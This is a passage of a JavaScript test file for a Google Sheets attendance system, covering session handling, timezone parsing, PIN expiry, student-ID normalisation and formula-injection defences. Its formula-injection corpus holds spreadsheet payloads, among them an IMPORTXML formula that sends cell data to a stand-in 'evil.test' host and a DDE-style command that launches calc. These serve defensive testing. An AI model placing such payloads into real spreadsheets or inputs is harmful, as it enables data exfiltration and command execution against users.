    lat: CLASS_LAT, lng: CLASS_LNG, accuracy: 10
  }, env.ctx.__NOW);
  assert.strictEqual(r1.ok, true);
  const sesId = r1.receipt.sessionId;

  env.ctx.handleTeacherControlSession(env.ss, { classId: 'C1', subAction: 'CANCEL_MISTAKEN_SESSION', requestId: 'CAN_1' });
  assert.strictEqual('DEV_OK_12345678_C1' in env.cacheStore, false, 'DEV_OK_ leaked after CANCEL_MISTAKEN_SESSION');
  assert.strictEqual(('SES_ATT_' + sesId + '_12345678') in env.cacheStore, false, 'SES_ATT_ leaked after CANCEL_MISTAKEN_SESSION');
  assert.strictEqual('REQ_REC_REQ_MIST_1' in env.cacheStore, false, 'REQ_REC_ leaked after CANCEL_MISTAKEN_SESSION');

  // Reopen a valid session; student tries new phone and lecturer unlocks
  env.ctx.handleTeacherStartSession(env.ss, { classId: 'C1', requestId: 'S_REAL' });
  const r2 = env.ctx.handleStudentCheckIn(env.ss, {
    studentId: '12345678', classId: 'C1', credential: cred2, requestId: 'REQ_REAL_2',
    lat: CLASS_LAT, lng: CLASS_LNG, accuracy: 10
  }, env.ctx.__NOW);
  assert.strictEqual(r2.code, 'ERR_CREDENTIAL_MISMATCH');
  const rst = env.ctx.handleTeacherResetDevice(env.ss, { studentId: '12345678', requestId: 'RST_AFTER_CAN' });
  assert.strictEqual(rst.boundPending, true, 'Student wrongly blocked by OLD_DEVICE_USED from cancelled session: ' + JSON.stringify(rst));
});

// ---------------- CATEGORY 2: TIMEZONE / CLOCK SKEW / PIN_10S ----------------

check('C2-01', 'Fuzz: formatIso/parseSheetTimeMs TZ round-trip invariant & NaN Date & writeManualMarksForDay_ across 4 TZs', () => {
  const rng = mulberry32(0xC0DE201);
  const tzs = ['America/New_York', 'UTC', 'Asia/Ho_Chi_Minh', 'Asia/Tokyo'];
  for (const tz of tzs) {
    const env = buildEnv({ qrTimeZone: tz, scriptTimeZone: 'UTC' });
    assert.strictEqual(env.ctx.parseSheetTimeMs(new Date(NaN)), 0, 'Invalid Date must return 0');
    for (let i = 0; i < 250; i++) {
      // Spread across 2026 including DST transitions in March & Nov
      const ms = Math.floor(Date.parse('2026-01-01T00:00:00Z') + rng() * 365 * 86400000);
      const expected = Math.floor(ms / 1000) * 1000;
      const iso = env.ctx.formatIso(ms);
      const round = env.ctx.parseSheetTimeMs(iso);
      assert.strictEqual(round, expected, `TZ=${tz} iso=${iso} got=${round} exp=${expected}`);
    }
    // Check writeManualMarksForDay_ constructs 15:00 in TIMEZONE, not host V8 TZ
    env.ctx.writeManualMarksForDay_(env.ss, 'C1', '2026-11-10', { '12345678': 'P' });
    const sesRows = env.ss.getSheetByName('Sessions_Log').v;
    const openedRaw = sesRows[sesRows.length - 1][3];
    const openedMs = env.ctx.parseSheetTimeMs(openedRaw);
    const localDayHour = gasFormatDate(new Date(openedMs), tz, 'yyyy-MM-dd') + ' ' + gasFormatDate(new Date(openedMs), tz, 'HH:mm');
    assert.strictEqual(localDayHour, '2026-11-10 15:00', `TZ=${tz} writeManualMarksForDay_ openedAt=${openedRaw} -> ${localDayHour}`);
  }
});

check('C2-02', 'handleCheckReceipt Sheet fallback formats Date Recorded_At cleanly (not Date.toString().slice(11,19))', () => {
  const recDate = new Date('2026-11-26T01:15:30Z'); // 08:15:30 ICT
  const env = buildEnv({
    attendRows: [
      ['Attendance_ID', 'Request_ID', 'Session_ID', 'Class_ID', 'Student_ID', 'Status', 'Recorded_At', 'Distance_m', 'Accuracy_m', 'Source'],
      ['ATT_1', 'RQ_REC_DATE', 'SES_C1_1', 'C1', '12345678', 'P', recDate, 5, 10, 'STUDENT_APP']
    ]
  });
  const res = env.ctx.handleCheckReceipt(env.ss, { requestId: 'RQ_REC_DATE', studentId: '12345678' });
  assert.strictEqual(res.ok, true);
  assert.ok(/^\d{2}:\d{2}(:\d{2})?$/.test(res.receipt.time), 'Corrupted time string from Date object: ' + JSON.stringify(res.receipt.time));
});

check('C2-03', 'Fuzz (2000 trials): evaluateRound2Pin10s_ checks expired -2..-6 before +1 mid-bucket & guards checkMs<=0', () => {
  const env = buildEnv();
  const cfg = { classId: 'C1', activeQrSecret: 'QR_C1_PIN_TEST' };
  const ses = { sessionId: 'SES_C1_R2_FUZZ' };
  const seed = env.ctx.getRound2PinSeed_(cfg.activeQrSecret, ses.sessionId);

  // Guard checkMs <= 0 / NaN
  for (const badMs of [0, -5000, NaN]) {
    const badRes = env.ctx.evaluateRound2Pin10s_(env.ss, '1234', cfg, ses, badMs, '12345678');
    assert.strictEqual(badRes.ok, false);
    assert.strictEqual(Number.isNaN(badRes.serverBucket), false, 'NaN serverBucket for checkMs=' + badMs);
  }

  // Deterministic witness where pin(b - 2) === pin(b + 1) and pin(b - 2) !== pin(b) && !== pin(b - 1)
  let witnessBucket = null;
  const baseB = 176414000;
  for (let b = baseB; b < baseB + 200000; b++) {
    const pExp = env.ctx.computePin4FromSeed(seed, b - 2);
    const pFut = env.ctx.computePin4FromSeed(seed, b + 1);
    if (pExp === pFut && pExp !== env.ctx.computePin4FromSeed(seed, b) && pExp !== env.ctx.computePin4FromSeed(seed, b - 1)) {
      witnessBucket = b;
      break;
    }
  }
  assert.ok(witnessBucket !== null, 'Must find deterministic -2 vs +1 collision witness');
  const colPin = env.ctx.computePin4FromSeed(seed, witnessBucket - 2);
  const resCol = env.ctx.evaluateRound2Pin10s_(env.ss, colPin, cfg, ses, witnessBucket * 10000 + 5000, '12345678');
  assert.strictEqual(resCol.code, 'PIN_EXPIRED', 'Mid-bucket -2/+1 collision returned ' + resCol.code + ' instead of PIN_EXPIRED');

  // 2000-trial partition property fuzz
  const rng = mulberry32(0xC203F022);
  for (let i = 0; i < 2000; i++) {
    const sid = 'FUZZ_' + (i % 50);
    const b = 176400000 + Math.floor(rng() * 50000);
    const offset = Math.floor(rng() * 10000);
    const checkMs = b * 10000 + offset;
    const p0 = env.ctx.computePin4FromSeed(seed, b);
    const pM1 = env.ctx.computePin4FromSeed(seed, b - 1);
    const pOld = env.ctx.computePin4FromSeed(seed, b - 2 - Math.floor(rng() * 5));
    const pFut1 = env.ctx.computePin4FromSeed(seed, b + 1);
    delete env.cacheStore['PIN_GUARD_' + ses.sessionId + '_' + sid];

    const r0 = env.ctx.evaluateRound2Pin10s_(env.ss, p0, cfg, ses, checkMs, sid);
    assert.strictEqual(r0.code, 'PIN_OK');

    if (pM1 !== p0) {
      const r1 = env.ctx.evaluateRound2Pin10s_(env.ss, pM1, cfg, ses, checkMs, sid);
      assert.strictEqual(r1.code, offset <= 2500 ? 'PIN_OK' : 'PIN_EXPIRED');
    }
    if (pOld !== p0 && pOld !== pM1 && !(pOld === pFut1 && (10000 - offset) <= 2000)) {
      const rOld = env.ctx.evaluateRound2Pin10s_(env.ss, pOld, cfg, ses, checkMs, sid);
      assert.strictEqual(rOld.code, 'PIN_EXPIRED', 'Expired PIN -2..-6 returned ' + rOld.code + ' at offset=' + offset);
    }
  }
});

check('C2-04', 'Midnight rollover: session opened at 23:50 and still open at 00:05 supports MANUAL_MARK and OPEN_ROUND_2 after close', () => {
  // 23:50 ICT on 2026-11-26 = 2026-11-26T16:50:00Z
  const tOpen = Date.parse('2026-11-26T16:50:00Z');
  const env = buildEnv({
    nowMs: tOpen,
    classRows: [
      ['Class_ID', 'Class_Name', 'Active_QR_Secret', 'Room_Lat', 'Room_Lng', 'Radius_Meters', 'Present_Mins', 'Late_Mins', 'Registration_Open'],
      ['C1', 'Evening Class', 'QR_C1_SEC', CLASS_LAT, CLASS_LNG, 100, 10, 20, 'YES'] // closes 00:20 ICT
    ]
  });
  env.ctx.handleTeacherStartSession(env.ss, { classId: 'C1', requestId: 'S_NIGHT' });

  // Advance to 00:05 ICT on 2026-11-27 = 2026-11-26T17:05:00Z
  env.setNow(Date.parse('2026-11-26T17:05:00Z'));
  const m = env.ctx.handleTeacherManualMark(env.ss, { classId: 'C1', studentId: '12345678', status: 'P', requestId: 'M_MIDNIGHT' });
  assert.strictEqual(m.ok, true, 'Manual mark on open overnight session failed: ' + JSON.stringify(m));

  env.ctx.handleTeacherControlSession(env.ss, { classId: 'C1', subAction: 'CLOSE_NOW', requestId: 'C_NIGHT' });
  const r2 = env.ctx.handleTeacherControlSession(env.ss, { classId: 'C1', subAction: 'OPEN_ROUND_2', requestId: 'R2_NIGHT' });
  assert.strictEqual(r2.ok, true, 'OPEN_ROUND_2 after closing overnight P1 failed: ' + JSON.stringify(r2));
});

check('C2-05', 'isSessionRowStillOpen_ requires closesMs > 0 and control check handles non-date col G ("YES")', () => {
  const env = buildEnv();
  const nowMs = env.ctx.__NOW;
  const futureIso = env.ctx.formatIso(nowMs + 3600000);
  const pastIso = env.ctx.formatIso(nowMs - 86400000);
  // Row 2: empty Closes_At
  env.ss.getSheetByName('Sessions_Log').appendRow(['SES_EMPTY_CLOSE', 'C1', 'lbl', pastIso, pastIso, '', '', CLASS_LAT, CLASS_LNG, 100, 'STATIC']);
  const openEmpty = env.ctx.isSessionRowStillOpen_(env.ss, { rowIndex: 2, sessionId: 'SES_EMPTY_CLOSE' }, nowMs);
  assert.strictEqual(openEmpty, false, 'Empty Closes_At must NOT be treated as open');

  // Row 3: yesterday session with non-date Closed_Manually_At='YES' and future Closes_At
  env.ss.getSheetByName('Sessions_Log').appendRow(['SES_TEXT_CLOSE', 'C1', 'lbl', pastIso, pastIso, futureIso, 'YES', CLASS_LAT, CLASS_LNG, 100, 'STATIC']);
  const ctrl = env.ctx.handleTeacherControlSession(env.ss, { classId: 'C1', subAction: 'CLOSE_NOW', requestId: 'CTRL_TXT' });
  assert.strictEqual(ctrl.code, 'ERR_NO_SESSION', 'Yesterday session with Closed_Manually_At="YES" was treated as open: ' + JSON.stringify(ctrl));
});

// ---------------- CATEGORY 3: LEADING ZEROS IN STUDENT ID ----------------

check('C3-01', 'Fuzz (500 trials): normalizeId strips leading apostrophes and invisible Unicode characters while preserving leading zeros', () => {
  const env = buildEnv();
  const cases = [
    ["'02200103", '02200103'],
    ["''02200103", '02200103'],
    ['\u200B02200103', '02200103'],
    ['02200103\uFEFF', '02200103'],
    ['\u200C0000\u200D', '0000'],
    ["' 001234 ", '001234']
  ];
  for (const [inp, exp] of cases) {
    assert.strictEqual(env.ctx.normalizeId(inp), exp, `normalizeId(${JSON.stringify(inp)})`);
  }
  const rng = mulberry32(0xC301F022);
  const invis = ['', '\u200B', '\u200C', '\u200D', '\uFEFF'];
  for (let i = 0; i < 500; i++) {
    const zeros = '0'.repeat(1 + Math.floor(rng() * 4));
    const tail = String(Math.floor(rng() * 999999)).padStart(4, '0');
    const canonical = zeros + tail;
    const prefix = (rng() < 0.5 ? "'" : '') + invis[Math.floor(rng() * invis.length)];
    const suffix = invis[Math.floor(rng() * invis.length)] + (rng() < 0.3 ? '.0' : '');
    const dirty = prefix + canonical + suffix;
    assert.strictEqual(env.ctx.normalizeId(dirty), canonical, `Fuzz normalizeId(${JSON.stringify(dirty)})`);
  }
});

check('C3-02', 'getClassAttendanceStatsMap_ uses getDisplayValues()+pickStudentIdCell_ for leading-zero IDs (ban & color overrides)', () => {
  const env = buildEnv({
    rosterRows: [
      ['No.', 'Student_ID', 'Full_Name', 'Total_Present', 'Total_Late', 'S1_18/11_Kết_quả_cuối'],
      [1, 2200103, 'Le Hoang', 0, 0, '']
    ],
    sessionRows: [
      ['Session_ID', 'Class_ID', 'Session_Label', 'Opened_At', 'Present_Until', 'Closes_At', 'Closed_Manually_At', 'Room_Lat', 'Room_Lng', 'Radius_m', 'QR_Mode'],
      ['SES_C1_PAST', 'C1', '18Nov_0800', '2026-11-18T08:00:00+07:00', '2026-11-18T08:05:00+07:00', '2026-11-18T08:15:00+07:00', '2026-11-18T08:15:00+07:00', CLASS_LAT, CLASS_LNG, 100, 'STATIC']
    ],
    attendRows: [
      ['Attendance_ID', 'Request_ID', 'Session_ID', 'Class_ID', 'Student_ID', 'Status', 'Recorded_At', 'Distance_m', 'Accuracy_m', 'Source'],
      ['ATT_1', 'R_P', 'SES_C1_PAST', 'C1', '02200103', 'P', '2026-11-18T08:01:00+07:00', 5, 10, 'STUDENT_APP']
    ]
  });
  const c1 = env.ss.getSheetByName('C1');
  c1.dispFmt['2,2'] = () => '02200103';
  c1.getRange(2, 1, 1, 3).setBackground('#ff0000'); // manual exam ban red row
  c1.getRange(2, 6, 1, 1).setBackground('#ffff00'); // yellow late override

  const stats = env.ctx.getClassAttendanceStatsMap_(env.ss, 'C1', true);
  assert.ok(stats['02200103'], 'Roster student 02200103 must exist in statsMap');
  assert.strictEqual(stats['02200103'].manualExamBan, true, 'Red-row manualExamBan lost for numeric-coerced 02200103');
  assert.strictEqual(stats['02200103'].examStatus, 'BAN');
  assert.strictEqual(stats['02200103'].L, 1, 'Yellow override lost for numeric-coerced 02200103');
});

check('C3-03', 'pickStudentIdCell_("0000"), Pin_Check_Log @ format, and handleCheckReceipt normalized studentId', () => {
  const env = buildEnv({
    attendRows: [
      ['Attendance_ID', 'Request_ID', 'Session_ID', 'Class_ID', 'Student_ID', 'Status', 'Recorded_At', 'Distance_m', 'Accuracy_m', 'Source'],
      ['ATT_1', 'RQ_LZ', 'SES_C1_1', 'C1', "'02200103", 'P', '2026-11-26T08:01:00+07:00', 5, 10, 'STUDENT_APP']
    ]
  });
  assert.strictEqual(env.ctx.pickStudentIdCell_(0, '0000'), '0000', 'pickStudentIdCell_(0, "0000")');
  assert.strictEqual(env.ctx.pickStudentIdCell_(2200103, ' 02200103 '), '02200103', 'pickStudentIdCell_ with spaces');

  env.ctx.logPinCheckAttempt_(env.ss, { sessionId: 'SES_PIN' }, { classId: 'C1' }, '02200103', '0042', 100, 100, 500, 0, 2500, 'PIN_OK');
  const pinSheet = env.ss.getSheetByName('Pin_Check_Log');
  assert.strictEqual(pinSheet._get(2, 4), '02200103', 'Pin_Check_Log stripped leading zero from Student_ID: ' + JSON.stringify(pinSheet._get(2, 4)));
  assert.strictEqual(pinSheet._get(2, 5), '0042', 'Pin_Check_Log stripped leading zero from Submitted_PIN: ' + JSON.stringify(pinSheet._get(2, 5)));

  const rec = env.ctx.handleCheckReceipt(env.ss, { requestId: 'RQ_LZ', studentId: '02200103' });
  assert.strictEqual(rec.ok, true);
  assert.strictEqual(rec.receipt.studentId, '02200103', 'handleCheckReceipt returned unnormalized studentId: ' + JSON.stringify(rec.receipt.studentId));
});

// ---------------- CATEGORY 4: FORMULA INJECTION ACROSS ALL WRITE PATHS ----------------

const FORMULA_CORPUS = [
  '=1+1',
  '=IMPORTXML("http://evil.test/?x="&B2,"//a")',
  '+cmd|\' /C calc\'!A0',
  '-1+1',
  '@SUM(1,1)',
  '\t=1+1',
  '\r=1+1',
  ' =1+1',
  '\u00A0=1+1'
];

check('C4-01', 'Formula Injection blocked on body.requestId -> Attendance_Log', () => {
  const cred = 'CRED_FORM_REQID_123456';
  for (let i = 0; i < FORMULA_CORPUS.length; i++) {
    const payload = FORMULA_CORPUS[i];
    const env = buildEnv();
    env.ctx.handleTeacherStartSession(env.ss, { classId: 'C1', requestId: 'S_FI_' + i });
    env.ctx.handleStudentCheckIn(env.ss, {
      studentId: '12345678', classId: 'C1', credential: cred, requestId: payload,
      lat: CLASS_LAT, lng: CLASS_LNG, accuracy: 10
    }, env.ctx.__NOW);
    assertNoFormulaInjection(env.ss.getSheetByName('Attendance_Log'), 'Attendance_Log');
  }
});

check('C4-02', 'Formula Injection blocked on body.qrPayload -> Pin_Check_Log', () => {
  const cred = 'CRED_FORM_PIN_12345678';
  for (let i = 0; i < FORMULA_CORPUS.length; i++) {
    const payload = 'PIN10:' + FORMULA_CORPUS[i];
    const env = buildEnv();
    env.ctx.handleTeacherStartSession(env.ss, { classId: 'C1', requestId: 'S_PIN_FI_' + i });
    env.ctx.handleTeacherControlSession(env.ss, { classId: 'C1', subAction: 'CLOSE_NOW', requestId: 'C_FI_' + i });
    env.ctx.handleTeacherControlSession(env.ss, { classId: 'C1', subAction: 'OPEN_ROUND_2', qrMode: 'PIN_10S', requestId: 'R2_FI_' + i });
    env.ctx.handleStudentCheckIn(env.ss, {
      studentId: '12345678', classId: 'C1', credential: cred, qrPayload: payload, requestId: 'RQ_PIN_FI_' + i,
      lat: CLASS_LAT, lng: CLASS_LNG, accuracy: 10
    }, env.ctx.__NOW);
    assertNoFormulaInjection(env.ss.getSheetByName('Pin_Check_Log'), 'Pin_Check_Log');
  }
});

check('C4-03', 'Formula Injection blocked on showAddClassWizard, Device_Registry canonicalName, rebuildSingleClassGrid; A9 =IMAGE preserved', () => {
  // 1. showAddClassWizard
  for (const badName of ['=HYPERLINK("http://evil","Click")', '+1+1', ' =1+1']) {
    const env = buildEnv({ prompts: [{ button: 'OK', text: '-BAD_ID' }, { button: 'OK', text: badName }] });
    env.ctx.showAddClassWizard();
    assertNoFormulaInjection(env.ss.getSheetByName('Classes_Config'), 'Classes_Config');
  }

  // 2. handleStudentOnboard + verifyStudentCredential canonicalName
  const envOnb = buildEnv({
    rosterRows: [
      ['No.', 'Student_ID', 'Full_Name', 'Total_Present', 'Total_Late'],
      [1, '12345678', '=HYPERLINK("http://evil","Stu")', 0, 0]
    ]
  });
  envOnb.ctx.handleStudentOnboard(envOnb.ss, { studentId: '12345678', credential: 'CRED_ONB_1234567890' });
  assertNoFormulaInjection(envOnb.ss.getSheetByName('Device_Registry'), 'Device_Registry');

  // 3. rebuildSingleClassGrid roster names & session headers
  const envGrid = buildEnv({
    rosterRows: [
      ['No.', 'Student_ID', 'Full_Name', 'Total_Present', 'Total_Late'],
      [1, '12345678', '+cmd|calc', 0, 0]
    ],
    sessionRows: [
      ['Session_ID', 'Class_ID', 'Session_Label', 'Opened_At', 'Present_Until', 'Closes_At', 'Closed_Manually_At', 'Room_Lat', 'Room_Lng', 'Radius_m', 'QR_Mode'],
      ['SES_F', 'C1', '=SUM(1,1)', '2026-11-26T08:00:00+07:00', '2026-11-26T08:05:00+07:00', '2026-11-26T08:15:00+07:00', '', CLASS_LAT, CLASS_LNG, 100, 'STATIC']
    ]
  });
  envGrid.ctx.rebuildSingleClassGrid(envGrid.ss, 'C1');
  assertNoFormulaInjection(envGrid.ss.getSheetByName('C1'), 'C1');

  // 4. Positive invariant: Setup_&_Dashboard!A9 MUST keep =IMAGE(...)
  const envQr = buildEnv();
  envQr.ctx.updateDashboardQRs(envQr.ss);
  const a9Formula = envQr.ss.getSheetByName('Setup_&_Dashboard').getRange('A9').getFormula();
  assert.ok(/^=IMAGE\("https:\/\/quickchart\.io\/qr\?/.test(a9Formula), 'A9 =IMAGE formula was broken: ' + a9Formula);
});

check('C4-04', 'Formula Injection blocked inside logAudit & auditOnboardReject_ (including whitespace/tab/CR prefixes)', () => {
  const env = buildEnv();
  for (let i = 0; i < FORMULA_CORPUS.length; i++) {
    const p = FORMULA_CORPUS[i];
    env.ctx.logAudit(env.ss, p, 'ACT', p, p);
    env.ctx.auditOnboardReject_(env.ss, 'ERR_' + i, p, 'LIM_' + i);
  }
  assertNoFormulaInjection(env.ss.getSheetByName('Audit_Log'), 'Audit_Log');
});

// ---------------- CATEGORY 5: OTHER HIDDEN BUGS & INVARIANTS ----------------

check('C5-01', 'System-Tab Protection Invariant: TEACHER_REBUILD_REPORT rejects all SYSTEM_TABS & _Sync_Base', () => {
  const env = buildEnv({
    extraSheets: [
      new FakeSheet('Pin_Check_Log', [['Timestamp', 'Session_ID'], ['t0', 'S1']]),
      new FakeSheet('_Sync_Base', [['classId', 'dayKey'], ['C1', '2026-11-26']])
    ],
    attendRows: [
      ['Attendance_ID', 'Request_ID', 'Session_ID', 'Class_ID', 'Student_ID', 'Status', 'Recorded_At', 'Distance_m', 'Accuracy_m', 'Source'],
      ['ATT_KEEP', 'R1', 'S1', 'C1', '12345678', 'P', '2026-11-26T08:00:00+07:00', 5, 10, 'STUDENT_APP']
    ]
  });
  const sysTabs = ['Setup_&_Dashboard', 'Classes_Config', 'Device_Registry', 'Sessions_Log', 'Attendance_Log', 'Audit_Log', 'Pin_Check_Log', '_Sync_Base'];
  for (const tab of sysTabs) {
    const sh = env.ss.getSheetByName(tab);
    const snapBefore = JSON.stringify(sh.v);
    const res = env.ctx.handleTeacherRebuildReport(env.ss, { classId: tab });
    assert.strictEqual(res.ok, false, `TEACHER_REBUILD_REPORT accepted system tab "${tab}": ${JSON.stringify(res)}`);
    assert.strictEqual(res.code, 'ERR_INVALID_CLASS');
    assert.strictEqual(JSON.stringify(sh.v), snapBefore, `System tab "${tab}" was mutated!`);
  }
});

check('C5-02', 'updateStudentClassAttendanceStatsCacheInPlace_ cold cache returns real stats instead of all-zero fallback', () => {
  const cred = 'CRED_COLD_STATS_123456';
  const env = buildEnv({
    sessionRows: [
      ['Session_ID', 'Class_ID', 'Session_Label', 'Opened_At', 'Present_Until', 'Closes_At', 'Closed_Manually_At', 'Room_Lat', 'Room_Lng', 'Radius_m', 'QR_Mode'],
      ['SES_C1_OLD', 'C1', '20Nov_0800', '2026-11-20T08:00:00+07:00', '2026-11-20T08:05:00+07:00', '2026-11-20T08:15:00+07:00', '2026-11-20T08:15:00+07:00', CLASS_LAT, CLASS_LNG, 100, 'STATIC']
    ],
    attendRows: [
      ['Attendance_ID', 'Request_ID', 'Session_ID', 'Class_ID', 'Student_ID', 'Status', 'Recorded_At', 'Distance_m', 'Accuracy_m', 'Source'],
      ['ATT_OLD', 'R_OLD', 'SES_C1_OLD', 'C1', '12345678', 'P', '2026-11-20T08:01:00+07:00', 5, 10, 'STUDENT_APP']
    ]
  });
  env.ctx.handleTeacherStartSession(env.ss, { classId: 'C1', requestId: 'S_NOW' });
  delete env.cacheStore['CLASS_ATT_STATS_V36_C1']; // cold cache!
  const res = env.ctx.handleStudentCheckIn(env.ss, {
    studentId: '12345678', classId: 'C1', credential: cred, requestId: 'RQ_COLD',
    lat: CLASS_LAT, lng: CLASS_LNG, accuracy: 10
  }, env.ctx.__NOW);
  assert.strictEqual(res.ok, true);
  assert.ok(res.receipt.attendanceStats.P >= 2, 'Cold cache returned zeroed stats: ' + JSON.stringify(res.receipt.attendanceStats));
});

check('C5-03', 'getSessionAttendanceMap enforces TEACHER_MANUAL > P > E > L precedence instead of last-row overwrite', () => {
  const env = buildEnv({
    attendRows: [
      ['Attendance_ID', 'Request_ID', 'Session_ID', 'Class_ID', 'Student_ID', 'Status', 'Recorded_At', 'Distance_m', 'Accuracy_m', 'Source'],
      ['ATT_1', 'R1', 'SES_P', 'C1', '12345678', 'P', '2026-11-26T08:01:00+07:00', 5, 10, 'STUDENT_APP'],
      ['ATT_2', 'R2', 'SES_P', 'C1', '12345678', 'L', '2026-11-26T08:09:00+07:00', 5, 10, 'STUDENT_APP'],
      ['ATT_3', 'R3', 'SES_M', 'C1', '12345678', 'E', '2026-11-26T08:01:00+07:00', 0, 0, 'TEACHER_MANUAL'],
      ['ATT_4', 'R4', 'SES_M', 'C1', '12345678', 'L', '2026-11-26T08:09:00+07:00', 5, 10, 'STUDENT_APP']
    ]
  });
  const m1 = env.ctx.getSessionAttendanceMap(env.ss, 'SES_P', true);
  assert.strictEqual(m1['12345678'].status, 'P', 'Expected P > L precedence, got ' + m1['12345678'].status);
  const m2 = env.ctx.getSessionAttendanceMap(env.ss, 'SES_M', true);
  assert.strictEqual(m2['12345678'].status, 'E', 'Expected TEACHER_MANUAL > STUDENT_APP precedence, got ' + m2['12345678'].status);
});

check('C5-04', 'handleTeacherGetState keeps today closed 0-checkin P1 session visible (activeSession !== null)', () => {
  const env = buildEnv();
  env.ctx.handleTeacherStartSession(env.ss, { classId: 'C1', requestId: 'S_ZERO' });
  env.ctx.handleTeacherControlSession(env.ss, { classId: 'C1', subAction: 'CLOSE_NOW', requestId: 'C_ZERO' });
  const st = env.ctx.handleTeacherGetState(env.ss, { classId: 'C1' });
  assert.ok(st.activeSession !== null, 'Closed 0-checkin P1 session disappeared from TEACHER_GET_STATE (hiding Round 2 / Reopen)');
});

check('C5-05', 'Fuzz (1000 trials): evaluateAttendanceRules_ avoids IEEE-754 WARN boundary drift & NaN propagation', () => {
  const env = buildEnv();
  const resAbs = env.ctx.evaluateAttendanceRules_(0, 0, 1, 0, false, {
    banMode: 'ABSENCES', banAbsences: 0.8, warnAbsMargin: 0.1, eToAbsence: 0.7
  });
  assert.strictEqual(resAbs.examStatus, 'WARN', '0.8 - 0.1 float drift missed WARN: ' + JSON.stringify(resAbs));

  const resScore = env.ctx.evaluateAttendanceRules_(0, 0, 0, 1, false, {
    banMode: 'SCORE', baseScore: 1, deductA: 0.2, banScoreBelow: 0.7, warnScoreMargin: 0.1
  });
  assert.strictEqual(resScore.examStatus, 'WARN', '0.7 + 0.1 float drift missed WARN: ' + JSON.stringify(resScore));

  const resNaN = env.ctx.evaluateAttendanceRules_(NaN, undefined, 'bad', 0, false, {});
  assert.strictEqual(Number.isFinite(resNaN.total), true, 'NaN count propagated into total: ' + JSON.stringify(resNaN));

  const rng = mulberry32(0xC505F022);
  for (let i = 0; i < 1000; i++) {
    const banAbs = (1 + Math.floor(rng() * 50)) / 10;
    const warnM = (1 + Math.floor(rng() * 20)) / 10;
    const target = Math.round((banAbs - warnM) * 100) / 100;
    if (target < 0) continue;
    const ev = env.ctx.evaluateAttendanceRules_(0, 0, 1, 0, false, {
      banMode: 'ABSENCES', banAbsences: banAbs, warnAbsMargin: warnM, eToAbsence: target
    });
    assert.strictEqual(ev.examStatus, 'WARN', `banAbs=${banAbs} warnM=${warnM} target=${target} -> ${ev.examStatus}`);
  }
});

check('C5-06', 'Fuzz (1000 trials): calculateHaversineMeters & nearestAnchorPoint_ & nearestDualCandidate_ never yield NaN on antipodes', () => {
  const env = buildEnv();
  const dAnti = env.ctx.calculateHaversineMeters(10, 100, -10, -80);
  assert.strictEqual(Number.isFinite(dAnti), true, 'Antipodal haversine returned NaN');
  const near = env.ctx.nearestAnchorPoint_(10, 100, [{ lat: -10, lng: -80 }, { lat: 10, lng: 100 }]);
  assert.strictEqual(near.distM, 0, 'NaN antipode poisoned nearestAnchorPoint_');
  const dual = env.ctx.nearestDualCandidate_({ candidates: [{ lat: -10, lng: -80 }, { lat: 10, lng: 100 }] }, 10, 100);
  assert.strictEqual(dual.idx, 1, 'NaN antipode poisoned nearestDualCandidate_');

  const rng = mulberry32(0xC506F022);
  for (let i = 0; i < 1000; i++) {
    const lat1 = (rng() * 180) - 90;
    const lng1 = (rng() * 360) - 180;
    const lat2 = i % 5 === 0 ? -lat1 : (rng() * 180) - 90;
    const lng2 = i % 5 === 0 ? (lng1 > 0 ? lng1 - 180 : lng1 + 180) : (rng() * 360) - 180;
    const d = env.ctx.calculateHaversineMeters(lat1, lng1, lat2, lng2);
    assert.strictEqual(Number.isFinite(d) && d >= 0, true, `Non-finite haversine at (${lat1},${lng1})->(${lat2},${lng2}): ${d}`);
  }
});

check('C5-07', 'handleStudentCheckIn rejects accuracy: 0 as ERR_GPS_UNAVAILABLE (preserving accuracy: undefined -> 999)', () => {
  const cred = 'CRED_ACC_ZERO_12345678';
  const env = buildEnv();
  env.ctx.handleTeacherStartSession(env.ss, {
    classId: 'C1', requestId: 'S_ACC', usePhoneGps: true, lat: CLASS_LAT, lng: CLASS_LNG, gpsAccuracy: 10
  });
  // 140m away from locked room (radius=100m); accuracy=0 wrongly coerces to 999 -> +50m allowance -> 90m <= 100m (false ACCEPT!)
  const r0 = env.ctx.handleStudentCheckIn(env.ss, {
    studentId: '12345678', classId: 'C1', credential: cred, requestId: 'RQ_ACC0',
    lat: CLASS_LAT + 0.00126, lng: CLASS_LNG, accuracy: 0
  }, env.ctx.__NOW);
  assert.strictEqual(r0.ok, false);
  assert.strictEqual(r0.code, 'ERR_GPS_UNAVAILABLE', 'accuracy=0 must be rejected as ERR_GPS_UNAVAILABLE, got ' + JSON.stringify(r0));

  // Preserve test-core.js:122 contract: undefined accuracy inside room still works
  const rUndef = env.ctx.handleStudentCheckIn(env.ss, {
    studentId: '12345678', classId: 'C1', credential: cred, requestId: 'RQ_ACCU',
    lat: CLASS_LAT, lng: CLASS_LNG, accuracy: undefined
  }, env.ctx.__NOW);
  assert.strictEqual(rUndef.ok, true, 'accuracy=undefined inside room must still succeed');
});

check('C5-08', 'startNewSemesterWizard clears Pin_Check_Log/_Undo_Backup_Cache/SES_ANCHOR_, publishGroups validates classId, flagDuplicateCoordsRow_ evicts REQ_REC_', () => {
  const env = buildEnv({
    extraSheets: [
      new FakeSheet('Pin_Check_Log', [['Ts', 'Sid'], ['t1', 's1']]),
      new FakeSheet('_Undo_Backup_Cache', [['chunk'], ['{}']])
    ]
  });
  env.cacheStore['SES_ANCHOR_SES1'] = '{}';
  env.cacheStore['PLACES_C1'] = '[]';
  env.cacheStore['GROUP_SPLIT_C1'] = '{}';
  env.cacheStore['DEV_PEND_12345678'] = '{}';
  env.cacheStore['DEV_SEEN_12345678'] = '1';
  env.cacheStore['DEV_REBOUND_12345678'] = '{}';
  env.ss.getSheetByName('Sessions_Log').appendRow(['SES1', 'C1', 'lbl', '2026-11-26T08:00:00+07:00', '', '', '', CLASS_LAT, CLASS_LNG, 100, 'STATIC']);
  env.ss.getSheetByName('Device_Registry').appendRow(['12345678', 'Name', 'h', '2026-11-26T08:00:00+07:00', 'ACTIVE', 0, '']);

  env.ctx.startNewSemesterWizard();
  assert.strictEqual(env.ss.getSheetByName('Pin_Check_Log').getLastRow() <= 1, true, 'Pin_Check_Log not cleared by startNewSemesterWizard');
  assert.strictEqual(env.ss.getSheetByName('_Undo_Backup_Cache'), null, '_Undo_Backup_Cache not removed by startNewSemesterWizard');
  ['SES_ANCHOR_SES1', 'PLACES_C1', 'GROUP_SPLIT_C1', 'DEV_PEND_12345678', 'DEV_SEEN_12345678', 'DEV_REBOUND_12345678'].forEach(k => {
